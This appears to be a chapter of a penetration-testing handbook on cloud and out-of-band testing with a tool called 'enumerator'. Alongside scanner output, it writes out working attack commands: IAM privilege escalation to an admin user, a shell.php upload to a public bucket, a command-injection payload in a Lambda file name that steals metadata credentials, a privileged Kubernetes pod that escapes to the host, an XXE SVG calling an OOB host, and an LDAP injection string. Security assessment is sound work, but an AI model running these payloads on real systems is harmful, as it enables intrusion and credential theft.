# Chapter 10: Cloud & OOB Testing

## Phase Overview

- **When**: Day 7-9 - After network layer (Chapter 9), parallel with attack paths (Chapter 11)
- **Prerequisites**: Cloud asset inventory (Chapter 2), network VPN endpoints (Chapter 9), API keys (Chapter 1)
- **Time**: 3-8 hours (depends on cloud footprint)
- **Deliverables**:
  - Cloud misconfiguration findings
  - IAM privilege escalation paths
  - Container/K8s security issues
  - Serverless function vulnerabilities
  - OOB interaction proofs (SSRF, DNS, SMTP)
  - Cloud-to-on-prem lateral movement

> **🔗 Handoff**: Consumes Chapter 2 (cloud assets), Chapter 9 (VPN/cloud connectors). Feeds Chapter 11 (attack paths), Chapter 12 (findings).

---

## 10.1 Cloud Testing Quick Reference

| Provider | Command | Focus |
|----------|---------|-------|
| AWS | `cloud aws` | IAM, S3, EC2, Lambda, EKS, RDS |
| Azure | `cloud azure` | Entra ID, Storage, AKS, Functions |
| GCP | `cloud gcp` | IAM, Storage, GKE, Cloud Run |
| Kubernetes | `cloud k8s` | RBAC, admissions, network policies |
| Serverless | `cloud serverless` | Functions, API Gateway, permissions |
| OOB | `oob` | DNS, HTTP, SMTP, LDAP interactions |

---

## 10.2 AWS Security Assessment

### Configure AWS Credentials

```bash
# From Chapter 1 - API key management
enumerator config apikey add --name aws_assess --type aws \
  --key-id AKIAXXXXXXXXXXXXXXXX \
  --secret XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX \
  --region us-east-1

# Or use env vars
export AWS_ACCESS_KEY_ID=AKIAXXXXXXXXXXXXXXXX
export AWS_SECRET_ACCESS_KEY=XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
export AWS_DEFAULT_REGION=us-east-1
```

### Full AWS Scan

```bash
enumerator cloud aws --program 1 --db scanner.db
```

Output:
```
[green]AWS security assessment complete[/green]
  Account: 123456789012 (examplecorp-prod)
  Region: us-east-1 (also scanned: us-west-2, eu-west-1)
  Duration: 12m 34s
  
  FINDINGS SUMMARY:
    CRITICAL: 4
    HIGH: 12
    MEDIUM: 28
    LOW: 45
  
  CRITICAL FINDINGS:
    1. S3 Bucket "examplecorp-backups" - PUBLIC READ + WRITE
       - 2.3TB of database backups, source code, configs
       - No encryption, no versioning
    
    2. IAM Role "EC2-Instance-Role" - AdministratorAccess
       - Attached to 47 EC2 instances
       - Trust policy allows any EC2 in account
    
    3. Lambda "process-uploads" - Wildcard S3 permissions
       - s3:* on * - can read/write all buckets
       - Environment variables contain DB passwords
    
    4. EKS Cluster "prod-cluster" - Public endpoint, no auth
       - Kubernetes API publicly accessible
       - system:anonymous has cluster-admin
```

### Specific AWS Checks

```bash
# S3 bucket analysis
enumerator cloud aws s3 --program 1 --db scanner.db

# IAM analysis
enumerator cloud aws iam --program 1 --db scanner.db

# EC2 analysis
enumerator cloud aws ec2 --program 1 --db scanner.db

# Lambda analysis
enumerator cloud aws lambda --program 1 --db scanner.db

# EKS/K8s analysis
enumerator cloud aws eks --program 1 --db scanner.db

# RDS analysis
enumerator cloud aws rds --program 1 --db scanner.db
```

---

## 10.3 IAM Privilege Escalation

### Find Escalation Paths

```bash
enumerator cloud aws iam-escalate --program 1 --db scanner.db
```

Output:
```
[green]IAM privilege escalation analysis[/green]
  Principal: arn:aws:iam::123456789012:role/DeveloperRole
  Current permissions: PowerUserAccess (no IAM)
  
  ESCALATION PATHS FOUND: 3
  
  PATH 1 (CreateUser + AttachPolicy):
    1. iam:CreateUser → create user "evil"
    2. iam:AttachUserPolicy → attach AdministratorAccess
    3. iam:CreateAccessKey → get keys for "evil"
    Result: FULL ADMIN
  
  PATH 2 (CreateRole + AssumeRole):
    1. iam:CreateRole → role with admin trust policy
    2. iam:AttachRolePolicy → attach AdministratorAccess
    3. sts:AssumeRole → assume admin role
    Result: FULL ADMIN
  
  PATH 3 (PutUserPolicy inline):
    1. iam:PutUserPolicy → add inline policy with "*"
    Result: FULL ADMIN
  
  [red]All 3 paths CONFIRMED exploitable[/red]
```

### Test Specific Escalation

```bash
# Test PATH 1
aws iam create-user --user-name test-escalation
aws iam attach-user-policy --user-name test-escalation --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam create-access-key --user-name test-escalation
# Cleanup
aws iam delete-access-key --user-name test-escalation --access-key-id AKIA...
aws iam detach-user-policy --user-name test-escalation --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam delete-user --user-name test-escalation
```

---

## 10.4 S3 Bucket Security

### Comprehensive S3 Audit

```bash
enumerator cloud aws s3 --detail --program 1 --db scanner.db
```

Key checks performed:
- Public read/write ACLs
- Bucket policies allowing `Principal: "*"`
- Missing encryption (SSE-S3, SSE-KMS)
- Missing versioning
- Missing logging
- Cross-account replication risks
- Object-level ACLs
- Pre-signed URL exposure

### S3 Exploitation

```bash
# List public bucket contents
aws s3 ls s3://examplecorp-backups --no-sign-request

# Download sensitive file
aws s3 cp s3://examplecorp-backups/prod-db-2024-01-15.sql.gz . --no-sign-request

# Upload malicious file (if write allowed)
aws s3 cp shell.php s3://examplecorp-backups/shell.php --no-sign-request

# Check for website hosting
aws s3 website s3://examplecorp-static --index-document index.html --error-document error.html
```

---

## 10.5 Lambda Function Analysis

### Lambda Security Review

```bash
enumerator cloud aws lambda --detail --program 1 --db scanner.db
```

Output:
```
[green]Lambda security analysis[/green]
  Functions analyzed: 34
  
  CRITICAL:
    process-uploads (Python 3.9)
      - Timeout: 15 min (max)
      - Memory: 3008 MB
      - Permissions: s3:* on *, dynamodb:* on *, rds:* on *
      - Env vars: DB_PASSWORD, API_KEY, JWT_SECRET
      - VPC: No (public internet access)
      - Layers: 3 (including custom with requests)
      - Code: Uses eval() on S3 event data
      - [red]RCE via S3 object key injection[/red]
  
  HIGH:
    resize-images (Node.js 18)
      - Permissions: s3:GetObject, s3:PutObject on all buckets
      - No input validation on image metadata
      - [yellow]Prototype pollution via EXIF[/yellow]
  
  MEDIUM:
    send-notifications (Python 3.9)
      - Permissions: sns:Publish on *
      - Env vars: SLACK_WEBHOOK, PAGERDUTY_KEY
      - [yellow]Secrets in environment variables[/yellow]
```

### Lambda Exploitation

```bash
# Invoke vulnerable Lambda with malicious payload
aws lambda invoke --function-name process-uploads \
  --payload '{"Records": [{"s3": {"bucket": {"name": "examplecorp-uploads"}, "object": {"key": "test$(curl http://169.254.169.254/latest/meta-data/iam/security-credentials/).jpg"}}}]}' \
  response.json

# Check response for metadata service exfiltration
cat response.json
```

---

## 10.6 EKS / Kubernetes Security

### EKS Cluster Assessment

```bash
enumerator cloud aws eks --program 1 --db scanner.db
```

Or for any K8s cluster:

```bash
enumerator cloud k8s --kubeconfig ~/.kube/config --program 1 --db scanner.db
```

Output:
```
[green]Kubernetes security assessment[/green]
  Cluster: prod-cluster (EKS 1.28)
  Nodes: 12 (mixed: 6x m5.large, 6x m5.xlarge)
  
  CRITICAL:
    - API server: Public endpoint, no IP restrictions
    - RBAC: system:anonymous bound to cluster-admin
    - PodSecurityPolicies: None (removed in 1.25+)
    - Admission controllers: Missing PodSecurity, NodeRestriction
  
  HIGH:
    - 3 pods running as root (nginx-ingress, monitoring, logging)
    - 2 pods with hostNetwork: true
    - 1 pod with hostPath: / (full node access)
    - Default service account automounted everywhere
    - No network policies (all pods can talk to all pods)
    - Secrets in environment variables (not mounted files)
  
  MEDIUM:
    - Resource limits missing on 23/47 containers
    - Liveness/readiness probes missing on 15/47
    - Image pull secrets not used (public images)
    - No RuntimeClass for gVisor/Kata
```

### K8s Exploitation

```bash
# Check anonymous access
kubectl --server=https://prod-cluster.eks.amazonaws.com \
  --insecure-skip-tls-verify \
  auth can-i '*' '*' --as=system:anonymous

# If yes, escalate
kubectl --server=https://prod-cluster.eks.amazonaws.com \
  --insecure-skip-tls-verify \
  --as=system:anonymous \
  create -f - <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: privileged-pod
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: nsenter
    image: alpine
    command: ["/bin/sh", "-c", "nsenter -t 1 -m -u -n -i sh"]
    securityContext:
      privileged: true
EOF
```

---

## 10.7 Azure Security Assessment

### Configure Azure Credentials

```bash
enumerator config apikey add --name azure_assess --type azure \
  --tenant-id xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx \
  --client-id xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx \
  --client-secret XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX \
  --subscription-id xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx
```

### Full Azure Scan

```bash
enumerator cloud azure --program 1 --db scanner.db
```

Key checks:
- Entra ID (Azure AD) conditional access, MFA, PIM
- Storage accounts: public access, encryption, networking
- AKS: RBAC, network policies, add-ons
- Functions: auth level, networking, identity
- Key Vault: access policies, purge protection, logging
- Subscriptions: Owner/Contributor counts, custom roles

---

## 10.8 GCP Security Assessment

### Configure GCP Credentials

```bash
enumerator config apikey add --name gcp_assess --type gcp \
  --service-account-key /path/to/key.json \
  --project-id examplecorp-prod
```

### Full GCP Scan

```bash
enumerator cloud gcp --program 1 --db scanner.db
```

Key checks:
- IAM: primitive roles, service account keys, workload identity
- Storage: uniform bucket-level access, public access prevention
- GKE: workload identity, network policies, shielded nodes
- Cloud Run: ingress settings, invoker permissions
- Cloud Functions: auth, networking, secrets
- Organization policies: constraints, custom roles

---

## 10.9 Serverless Security (Cross-Provider)

### Function Security Testing

```bash
enumerator cloud serverless --target https://api.examplecorp.com \
  --provider aws --program 1 --db scanner.db
```

Checks:
- Event injection (S3, SQS, SNS, EventBridge, HTTP)
- IAM role permissions (least privilege)
- Environment variable secrets
- VPC configuration
- Concurrency limits
- Timeout settings
- Dependency vulnerabilities
- Code injection vectors

---

## 10.10 OOB (Out-of-Band) Interaction Testing

### OOB Server Setup

```bash
# Start OOB listener (built-in)
enumerator oob start --port 8080 --domain oob.examplecorp.com
```

Or use external:
```bash
# Interactsh (projectdiscovery)
interactsh-client -server oob.examplecorp.com -o interactions.json

# Burp Collaborator
# Configure in Burp Suite → Collaborator
```

### SSRF with OOB

```bash
# Test SSRF via web app
curl "https://app.examplecorp.com/api/fetch?url=http://oob.examplecorp.com/ssrf-test-123"

# Test SSRF via file upload (XML, SVG, PDF)
# SVG with external entity
cat > ssrf.svg <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://oob.examplecorp.com/xxe-123">]>
<svg>&xxe;</svg>
EOF

# Test via parameter
curl -X POST https://app.examplecorp.com/api/import \
  -F "file=@ssrf.svg"
```

### DNS Exfiltration

```bash
# Subdomain brute force with OOB callback
for sub in admin test dev staging prod; do
  curl "https://app.examplecorp.com/api/check?domain=${sub}.oob.examplecorp.com"
done

# Check OOB logs for which subdomains exist
cat interactions.json
```

### SMTP/LDAP OOB

```bash
# Test SMTP injection
curl -X POST https://app.examplecorp.com/api/feedback \
  -d 'email=test@oob.examplecorp.com&message=test'

# Test LDAP injection (if app does LDAP lookups)
curl "https://app.examplecorp.com/api/user?uid=*)(cn=*))%00"
# If vulnerable, may trigger LDAP query to oob.examplecorp.com
```

### OOB Log Analysis

```bash
enumerator oob logs --since 1h --program 1 --db scanner.db
```

Output:
```
[green]OOB interactions captured[/green]
  Total: 23 interactions
  
  HTTP (15):
    2024-01-15 10:23:45  GET /ssrf-test-123  10.0.1.5 (nginx)
    2024-01-15 10:24:12  GET /xxe-123        10.0.1.15 (mail)
    2024-01-15 10:25:33  POST /callback      10.0.10.20 (app)
    ...
  
  DNS (7):
    2024-01-15 10:23:46  A     admin.oob.examplecorp.com  10.0.1.10
    2024-01-15 10:23:47  A     test.oob.examplecorp.com   10.0.1.10
    ...
  
  SMTP (1):
    2024-01-15 10:26:11  MAIL FROM: <test@oob.examplecorp.com>
  
  [red]CONFIRMED VULNERABILITIES[/red]:
    - SSRF on /api/fetch (nginx host)
    - XXE on /api/import (mail host)
    - DNS exfiltration via /api/check
```

---

## 10.11 Cloud-to-On-Prem Lateral Movement

### VPN/Direct Connect Analysis

```bash
# From Chapter 9 SNMP - VPN endpoints found
# Test cloud-to-on-prem via VPN

# AWS VPN
aws ec2 describe-vpn-connections --filters Name=state,Values=available

# Azure VPN
az network vnet-gateway list --query "[].{name:name, ip:ipConfigurations[0].publicIpAddress.id}"

# GCP VPN
gcloud compute vpn-tunnels list --filter="status:ESTABLISHED"
```

### Cloud Metadata Service SSRF

```bash
# AWS IMDSv2
curl -H "X-aws-ec2-metadata-token: $(curl -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Azure IMDS
curl -H "Metadata: true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

# GCP Metadata
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
```

### Cross-Plane Privilege Escalation

```bash
# If compromised cloud has access to on-prem via VPN/Direct Connect
# Check for:
# 1. Cloud IAM roles that can manage on-prem AD (Azure AD Connect)
# 2. SSM/Run Command on hybrid instances
# 3. Arc-enabled servers with excessive permissions
# 4. Shared storage (EFS/FSx mounted on-prem)
```

---

## 10.12 Complete Cloud Assessment Workflow

```bash
#!/bin/bash
# cloud_assessment.sh

PROGRAM=1
DB=scanner.db

echo "[+] AWS assessment..."
enumerator cloud aws --program $PROGRAM --db $DB
enumerator cloud aws iam-escalate --program $PROGRAM --db $DB

echo "[+] Azure assessment..."
enumerator cloud azure --program $PROGRAM --db $DB

echo "[+] GCP assessment..."
enumerator cloud gcp --program $PROGRAM --db $DB

echo "[+] Kubernetes assessment..."
enumerator cloud k8s --kubeconfig ~/.kube/config --program $PROGRAM --db $DB

echo "[+] Serverless assessment..."
enumerator cloud serverless --target https://api.examplecorp.com --provider aws --program $PROGRAM --db $DB

echo "[+] OOB testing..."
enumerator oob start --port 8080 --domain oob.examplecorp.com
# Run SSRF/XXE tests manually or via browser automation
enumerator oob logs --since 2h --program $PROGRAM --db $DB
enumerator oob stop
```

---

## 10.13 Pro Tips & Gotchas

> **⚡ Pro Tip**: Use **read-only credentials** for cloud assessments. Never use admin keys.

> **⚡ Pro Tip**: OOB server **must be accessible** from target cloud VPC. Test connectivity first.

> **⚡ Pro Tip**: Cloud scans **take time**. Run overnight for large accounts.

> **⚠️ Gotcha**: AWS IMDSv2 **requires token**. IMDSv1 is disabled by default now.

> **⚠️ Gotcha**: Azure/GCP metadata **different endpoints**. Use correct headers.

> **⚠️ Gotcha**: K8s anonymous access **often enabled** on managed clusters (EKS/AKS/GKE).

> **⚠️ Gotcha**: Serverless functions **may have VPC access** to internal resources.

> **⚠️ Gotcha**: OOB interactions **prove SSRF/XXE** but not always impact. Chain with Chapter 11.

> **🔗 Handoff**: Chapter 11 (Attack Paths) consumes:
> - IAM escalation paths → privilege escalation edges
> - S3 public buckets → data exfiltration nodes
> - Lambda RCE → initial access nodes
> - K8s cluster-admin → lateral movement edges
> - OOB confirmations → vulnerability validation
> - VPN/Direct Connect → cloud-to-on-prem edges